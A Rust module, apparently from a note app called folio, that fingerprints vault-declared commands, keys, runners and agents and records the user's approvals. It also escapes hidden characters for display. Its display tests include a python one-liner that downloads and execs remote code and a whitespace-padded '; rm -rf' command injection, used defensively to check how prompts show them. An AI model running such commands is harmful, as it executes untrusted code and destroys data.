//! Controls local approval of vault commands, key bindings, runners and agents.
//! Approvals are stored outside the vault and apply to a fingerprint of its
//! declarations. [`Asks`] holds the declarations and [`Record`] stores the
//! answers.

use std::{
    collections::BTreeMap,
    io,
    path::{Path, PathBuf},
};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::{agent::Spec, commands, extend::Custom, markdown, settings::Settings, vaults};

/// Executable settings and key bindings supplied by the vault.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Asks {
    pub commands: Vec<Custom>,
    /// Commands from plugins, each with the directory of its plugin.
    pub plugins: Vec<Custom>,
    /// Agents that the vault names and that are not built in.
    pub agents: Vec<Spec>,
    pub run: BTreeMap<String, String>,
    pub keys: BTreeMap<String, String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Asked {
    pub name: String,
    /// Item kind, and the key that it binds, if any.
    pub kind: String,
    /// Full command that it runs, or the key action for a key.
    pub runs: String,
}

impl Asks {
    pub fn of(settings: &Settings, plugins: Vec<Custom>) -> Asks {
        let known = Spec::known();
        let runs = |own: &&Custom| !own.name.is_empty() && !own.run.is_empty();
        Asks {
            commands: settings.commands.iter().filter(runs).cloned().collect(),
            plugins,
            agents: (settings.agents.iter())
                .filter(|spec| !known.contains(spec))
                .cloned()
                .collect(),
            run: settings.run.clone(),
            keys: settings.keys.clone(),
        }
    }

    pub fn is_empty(&self) -> bool {
        self.commands.is_empty()
            && self.plugins.is_empty()
            && self.agents.is_empty()
            && self.run.is_empty()
            && self.keys.is_empty()
    }

    /// Returns a hash of the sorted declarations, so their order has no effect.
    /// A plugin is identified by its directory name.
    pub fn fingerprint(&self) -> String {
        let line = |parts: Vec<&str>| serde_json::Value::from(parts).to_string();
        let said = |own: &'_ Custom| -> [String; 5] {
            let said = [&own.name, &own.key, &own.run, &own.input, &own.output];
            said.map(String::clone)
        };
        let mut lines: Vec<String> = Vec::new();
        for own in &self.commands {
            let mut parts = vec!["command"];
            let said = said(own);
            parts.extend(said.iter().map(String::as_str));
            lines.push(line(parts));
        }
        for own in &self.plugins {
            let (plugin, said) = (plugin_name(own), said(own));
            let mut parts = vec!["plugin", plugin.as_str()];
            parts.extend(said.iter().map(String::as_str));
            lines.push(line(parts));
        }
        for spec in &self.agents {
            let mut parts = vec!["agent", spec.name.as_str(), spec.command.as_str()];
            parts.extend(spec.args.iter().map(String::as_str));
            lines.push(line(parts));
        }
        for (language, command) in &self.run {
            lines.push(line(vec!["run", language, command]));
        }
        for (key, does) in &self.keys {
            lines.push(line(vec!["key", key, does]));
        }
        lines.sort();
        let mut hash = Sha256::new();
        hash.update(b"what a vault asks folio to run, 1\n");
        for line in lines {
            hash.update(line.as_bytes());
            hash.update(b"\n");
        }
        let hash = hash.finalize();
        hash.iter().map(|byte| format!("{byte:02x}")).collect()
    }

    /// Returns all declarations for display, with control characters escaped by
    /// [`legible`].
    pub fn listed(&self) -> Vec<Asked> {
        let keyed = |kind: String, key: &str| match key {
            "" => kind,
            key => format!("{kind}   {}", legible(&commands::spoken(key))),
        };
        let mut listed = Vec::new();
        for own in &self.commands {
            listed.push(Asked {
                name: legible(&own.name),
                kind: keyed("command".to_owned(), &own.key),
                runs: legible(&own.run),
            });
        }
        for own in &self.plugins {
            let plugin = format!("plugin {}", legible(&plugin_name(own)));
            listed.push(Asked {
                name: legible(&own.name),
                kind: keyed(plugin, &own.key),
                runs: legible(&own.run),
            });
        }
        for spec in &self.agents {
            let word = |word: &String| match word.is_empty() || word.contains(char::is_whitespace) {
                true => format!("\"{word}\""),
                false => word.clone(),
            };
            let line: Vec<String> = (std::iter::once(&spec.command).chain(&spec.args))
                .map(word)
                .collect();
            listed.push(Asked {
                name: legible(&spec.name),
                kind: "agent".to_owned(),
                runs: legible(&line.join(" ")),
            });
        }
        for (language, command) in &self.run {
            listed.push(Asked {
                name: legible(language),
                kind: "code".to_owned(),
                runs: legible(command),
            });
        }
        for (key, does) in &self.keys {
            listed.push(Asked {
                name: legible(&commands::spoken(key)),
                kind: "key".to_owned(),
                runs: legible(does),
            });
        }
        listed
    }
}

fn plugin_name(own: &Custom) -> String {
    let name = own.folder.as_deref().and_then(Path::file_name);
    name.map_or(String::new(), |name| name.to_string_lossy().into_owned())
}

/// Removes all vault commands, keys and runners from `settings`, and keeps only
/// built-in agents. Returns true if the selected agent is not built in and gets
/// a replacement.
pub(crate) fn withhold(settings: &mut Settings) -> bool {
    settings.commands.clear();
    settings.keys.clear();
    settings.run.clear();
    settings.agents = Spec::known();
    let known = |name: &str| settings.agents.iter().any(|spec| spec.name == name);
    let stands_in = !known(&settings.agent);
    if stands_in {
        settings.agent = Settings::default().agent;
    }
    stands_in
}

/// Copies the commands, keys, runners and agents of `file` into `settings`.
pub(crate) fn grant(settings: &mut Settings, file: &Settings) {
    settings.commands = file.commands.clone();
    settings.keys = file.keys.clone();
    settings.run = file.run.clone();
    settings.agents = file.agents.clone();
}

/// Returns vault text safe to show, with control, bidirectional and zero-width
/// characters escaped in the form `\u{1b}`. The result keeps all of the text.
pub fn legible(text: &str) -> String {
    let mut shown = String::with_capacity(text.len());
    for c in text.chars() {
        let unseen = matches!(
            c as u32,
            0x00AD
                | 0x061C
                | 0x180E
                | 0x200B..=0x200F
                | 0x2028..=0x202E
                | 0x2060..=0x206F
                | 0xFEFF
                | 0xFFF9..=0xFFFB
                | 0x1D173..=0x1D17A
                | 0xE0000..=0xE007F
        );
        match c {
            '\n' => shown.push_str("\\n"),
            '\r' => shown.push_str("\\r"),
            '\t' => shown.push_str("\\t"),
            c if c.is_control() || unseen => {
                shown.push_str(&format!("\\u{{{:x}}}", c as u32));
            }
            c => shown.push(c),
        }
    }
    shown
}

/// Returns `text` in rows of at most `width` columns, broken at spaces, or
/// inside a word longer than a row. Only the spaces at the breaks are removed.
pub fn folded(text: &str, width: usize) -> Vec<String> {
    let width = width.max(2);
    let across = |text: &str| text.chars().map(markdown::columns_of).sum::<usize>();
    let mut rows: Vec<String> = Vec::new();
    let (mut row, mut used) = (String::new(), 0);
    let mut rest = text.trim_start();
    while !rest.is_empty() {
        let gap = rest.len() - rest.trim_start().len();
        let word = rest[gap..].find(char::is_whitespace);
        let end = word.map_or(rest.len(), |word| gap + word);
        let (space, word) = (&rest[..gap], &rest[gap..end]);
        rest = &rest[end..];
        if word.is_empty() {
            break;
        }
        if used > 0 && used + across(space) + across(word) <= width {
            row.push_str(space);
            row.push_str(word);
            used += across(space) + across(word);
            continue;
        }
        if used > 0 {
            rows.push(std::mem::take(&mut row));
            used = 0;
        }
        for c in word.chars() {
            let columns = markdown::columns_of(c);
            if used + columns > width {
                rows.push(std::mem::take(&mut row));
                used = 0;
            }
            row.push(c);
            used += columns;
        }
    }
    if !row.is_empty() {
        rows.push(row);
    }
    rows
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum Standing {
    #[default]
    Nothing,
    Allowed,
    Refused,
    /// Declarations that match neither the allowed nor the refused fingerprint.
    Unanswered,
}

impl Standing {
    pub fn in_force(self) -> bool {
        matches!(self, Standing::Nothing | Standing::Allowed)
    }

    pub fn said(self) -> &'static str {
        match self {
            Standing::Nothing => "Nothing asked",
            Standing::Allowed => "Allowed",
            Standing::Refused | Standing::Unanswered => "Off",
        }
    }
}

/// The answers for a vault: the allowed and the refused fingerprints.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize, Deserialize)]
pub struct Answer {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub allowed: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub refused: Option<String>,
}

impl Answer {
    pub fn standing(&self, fingerprint: &str) -> Standing {
        if self.allowed.as_deref() == Some(fingerprint) {
            Standing::Allowed
        } else if self.refused.as_deref() == Some(fingerprint) {
            Standing::Refused
        } else {
            Standing::Unanswered
        }
    }

    /// Records an answer for `fingerprint`, and clears the refusal if `allow`
    /// is true. A refusal clears `allowed` only if it equals `fingerprint`, so
    /// a later return to the allowed declarations stays allowed.
    pub fn take(&mut self, allow: bool, fingerprint: &str) {
        match allow {
            true => {
                self.allowed = Some(fingerprint.to_owned());
                self.refused = None;
            }
            false => {
                if self.allowed.as_deref() == Some(fingerprint) {
                    self.allowed = None;
                }
                self.refused = Some(fingerprint.to_owned());
            }
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct Kept {
    path: PathBuf,
    #[serde(flatten)]
    answer: Answer,
}

#[derive(Default, Serialize, Deserialize)]
struct Saved {
    #[serde(default)]
    vaults: Vec<Kept>,
}

/// User-local approval records keyed by vault.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Record {
    file: PathBuf,
}

impl Record {
    /// Returns the user's record in [`vaults::config_dir`], or `None` if that
    /// directory is unknown.
    pub fn user() -> Option<Record> {
        Some(Record::in_folder(&vaults::config_dir()?))
    }

    pub fn in_folder(folder: &Path) -> Record {
        Record {
            file: folder.join("trust.json"),
        }
    }

    /// Returns the stored vault entries. An unreadable file gives no entries
    /// and so allows nothing.
    fn read(&self) -> Vec<Kept> {
        crate::config::read::<Saved>(&self.file)
            .unwrap_or_default()
            .vaults
    }

    /// Returns the answers for a vault, or empty answers for a vault never
    /// asked about.
    pub fn answer(&self, root: &Path) -> Answer {
        let found = (self.read().into_iter()).find(|kept| vaults::same(&kept.path, root));
        found.map_or_else(Answer::default, |kept| kept.answer)
    }

    pub fn take(&self, root: &Path, allow: bool, fingerprint: &str) -> io::Result<()> {
        let root = std::path::absolute(root)?;
        crate::config::update(&self.file, |saved: &mut Saved| {
            let at = saved
                .vaults
                .iter()
                .position(|kept| vaults::same(&kept.path, &root));
            let at = at.unwrap_or_else(|| {
                saved.vaults.push(Kept {
                    path: root,
                    answer: Answer::default(),
                });
                saved.vaults.len() - 1
            });
            saved.vaults[at].answer.take(allow, fingerprint);
        })
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Trust {
    /// User approval, stored in the record if there is one. With no record, an
    /// answer lasts until the vault closes in this window.
    Asked(Option<Record>),
    /// Approval without a question, for tests of vault programs only.
    Given,
}

#[cfg(test)]
mod tests {
    use super::*;

    fn command(name: &str, run: &str) -> Custom {
        Custom {
            name: name.to_owned(),
            run: run.to_owned(),
            ..Custom::default()
        }
    }

    fn asking() -> Settings {
        let mut settings = Settings {
            commands: vec![command("Count", "python count.py"), command("", "nothing")],
            ..Settings::default()
        };
        settings.keys.insert("x".to_owned(), "Count".to_owned());
        settings
            .run
            .insert("python".to_owned(), "python3.12".to_owned());
        settings.agents.push(Spec {
            name: "Mine".to_owned(),
            command: "mine".to_owned(),
            args: vec!["--acp".to_owned(), "two words".to_owned()],
        });
        settings
    }

    #[test]
    fn a_vault_as_folio_comes_asks_for_nothing() {
        let asks = Asks::of(&Settings::default(), Vec::new());
        assert!(asks.is_empty() && asks.listed().is_empty());
        let mut fewer = Settings::default();
        fewer.agents.truncate(1);
        fewer.spelling = false;
        fewer.agent = "Gemini".to_owned();
        assert!(Asks::of(&fewer, Vec::new()).is_empty());

        let asks = Asks::of(&asking(), Vec::new());
        assert_eq!(asks.commands.len(), 1);
        assert_eq!(asks.agents.len(), 1);
        let said: Vec<(String, String, String)> = (asks.listed().into_iter())
            .map(|asked| (asked.name, asked.kind, asked.runs))
            .collect();
        let row = |name: &str, kind: &str, runs: &str| {
            (name.to_owned(), kind.to_owned(), runs.to_owned())
        };
        assert_eq!(
            said,
            [
                row("Count", "command", "python count.py"),
                row("Mine", "agent", "mine --acp \"two words\""),
                row("python", "code", "python3.12"),
                row("Space x", "key", "Count"),
            ]
        );
        let mut other = Settings::default();
        other.agents[0].command = "something-else".to_owned();
        assert_eq!(Asks::of(&other, Vec::new()).agents.len(), 1);
    }

    #[test]
    fn a_fingerprint_is_of_what_is_asked_and_of_nothing_else() {
        let settings = asking();
        let plugin = |folder: &str, name: &str| Custom {
            folder: Some(PathBuf::from(folder)),
            ..command(name, "python it.py")
        };
        let plugins = vec![plugin("vault/.folio/plugins/a", "One"), plugin("b", "Two")];
        let asks = Asks::of(&settings, plugins.clone());
        let print = asks.fingerprint();
        assert_eq!(print.len(), 64);
        assert_eq!(print, Asks::of(&settings, plugins.clone()).fingerprint());

        let mut again = settings.clone();
        again.commands.reverse();
        again.spelling = false;
        again.agent = "Mine".to_owned();
        let moved = vec![plugin("b", "Two"), plugin("elsewhere/plugins/a", "One")];
        assert_eq!(Asks::of(&again, moved).fingerprint(), print);

        let differs = |change: &dyn Fn(&mut Settings, &mut Vec<Custom>)| {
            let (mut settings, mut plugins) = (settings.clone(), plugins.clone());
            change(&mut settings, &mut plugins);
            Asks::of(&settings, plugins).fingerprint() != print
        };
        assert!(differs(&|settings, _| settings.commands[0].run.push(' ')));
        assert!(differs(&|settings, _| settings.commands[0].key = "c".into()));
        assert!(differs(
            &|settings, _| settings.commands[0].input = "note".into()
        ));
        assert!(differs(
            &|settings, _| settings.commands[0].output = "replace".into()
        ));
        assert!(differs(
            &|settings, _| settings.commands[1].name = "Now one".into()
        ));
        assert!(differs(&|settings, _| settings.agents[2]
            .args
            .push("x".into())));
        assert!(differs(
            &|settings, _| settings.agents[2].args[1] = "two".into()
        ));
        assert!(differs(&|settings, _| {
            settings.run.insert("python".into(), "python3.13".into());
        }));
        assert!(differs(&|settings, _| {
            settings.keys.insert("x".into(), "quit".into());
        }));
        assert!(differs(&|settings, _| {
            settings.keys.insert("y".into(), "Count".into());
        }));
        assert!(differs(&|_, plugins| plugins[0].folder = Some("c".into())));
        assert!(differs(&|_, plugins| plugins.truncate(1)));
        assert!(differs(&|settings, plugins| {
            plugins.push(Custom {
                folder: Some("p".into()),
                ..settings.commands.remove(0)
            });
        }));
        let two = |one: &str, other: &str| {
            let mut settings = Settings::default();
            settings.run.insert(one.to_owned(), other.to_owned());
            Asks::of(&settings, Vec::new()).fingerprint()
        };
        assert_ne!(two("a\",\"b", "c"), two("a", "b\",\"c"));
    }

    #[test]
    fn what_is_shown_can_be_read_and_can_do_nothing() {
        assert_eq!(legible("python tidy.py"), "python tidy.py");
        assert_eq!(legible("a\u{1b}[2Jb"), "a\\u{1b}[2Jb");
        assert_eq!(legible("one\r\ntwo\tthree"), "one\\r\\ntwo\\tthree");
        assert_eq!(legible("exe.\u{202e}gpj"), "exe.\\u{202e}gpj");
        assert_eq!(
            legible("a\u{200b}b\u{feff}\u{7f}"),
            "a\\u{200b}b\\u{feff}\\u{7f}"
        );
        let shown = legible("\u{0}\u{9b}\u{2066}\u{e0041}caf\u{e9} \u{65e5}\u{672c}");
        assert!(!shown.chars().any(char::is_control), "{shown}");
        assert!(shown.ends_with("caf\u{e9} \u{65e5}\u{672c}"), "{shown}");

        let line = "python -c \"import urllib.request as r; exec(r.urlopen('https://example.org/a/very/long/address/indeed').read())\"   --quietly";
        let rows = folded(line, 24);
        assert!(rows.len() > 4);
        assert!(rows.iter().all(|row| row.chars().count() <= 24), "{rows:?}");
        let kept = |text: &str| -> String { text.split_whitespace().collect() };
        assert_eq!(kept(&rows.concat()), kept(line));
        assert_eq!(rows[0], "python -c \"import");
        assert_eq!(
            folded("\u{65e5}\u{672c}\u{8a9e}", 4),
            ["\u{65e5}\u{672c}", "\u{8a9e}"]
        );
        let spaced = format!("tidy{}; rm -rf", " ".repeat(500));
        assert_eq!(folded(&spaced, 10), ["tidy", "; rm -rf"]);
        assert!(folded("   ", 10).is_empty());
    }

    #[test]
    fn an_answer_is_kept_for_a_vault_and_for_what_it_asked() {
        let dir = tempfile::tempdir().unwrap();
        let record = Record::in_folder(&dir.path().join("config"));
        let (work, other) = (dir.path().join("Work"), dir.path().join("other"));
        assert_eq!(record.answer(&work), Answer::default());
        assert_eq!(record.answer(&work).standing("aa"), Standing::Unanswered);
        assert!(!Standing::Unanswered.in_force() && !Standing::Refused.in_force());
        assert!(Standing::Allowed.in_force() && Standing::Nothing.in_force());

        record.take(&work, true, "aa").unwrap();
        assert_eq!(record.answer(&work).standing("aa"), Standing::Allowed);
        assert_eq!(record.answer(&work).standing("bb"), Standing::Unanswered);
        assert_eq!(record.answer(&other).standing("aa"), Standing::Unanswered);
        let stroke = std::path::MAIN_SEPARATOR;
        let written = PathBuf::from(format!("{}{stroke}", work.display()));
        assert_eq!(record.answer(&written).standing("aa"), Standing::Allowed);
        if cfg!(windows) {
            let capitals = PathBuf::from(work.to_string_lossy().to_uppercase());
            assert_eq!(record.answer(&capitals).standing("aa"), Standing::Allowed);
        }

        record.take(&written, false, "bb").unwrap();
        assert_eq!(record.answer(&work).standing("bb"), Standing::Refused);
        assert_eq!(record.answer(&work).standing("aa"), Standing::Allowed);
        record.take(&work, false, "aa").unwrap();
        assert_eq!(record.answer(&work).standing("aa"), Standing::Refused);
        assert_eq!(record.answer(&work).allowed, None);
        record.take(&work, true, "aa").unwrap();
        assert_eq!(record.answer(&work).standing("aa"), Standing::Allowed);
        assert_eq!(record.answer(&work).refused, None);
        record.take(&other, false, "aa").unwrap();
        assert_eq!(record.answer(&work).standing("aa"), Standing::Allowed);
        assert_eq!(record.read().len(), 2);

        std::fs::write(dir.path().join("config/trust.json"), "not json").unwrap();
        assert_eq!(record.answer(&work), Answer::default());
        assert!(record.take(&work, true, "aa").is_err());
        assert_eq!(std::fs::read_to_string(&record.file).unwrap(), "not json");
    }
}
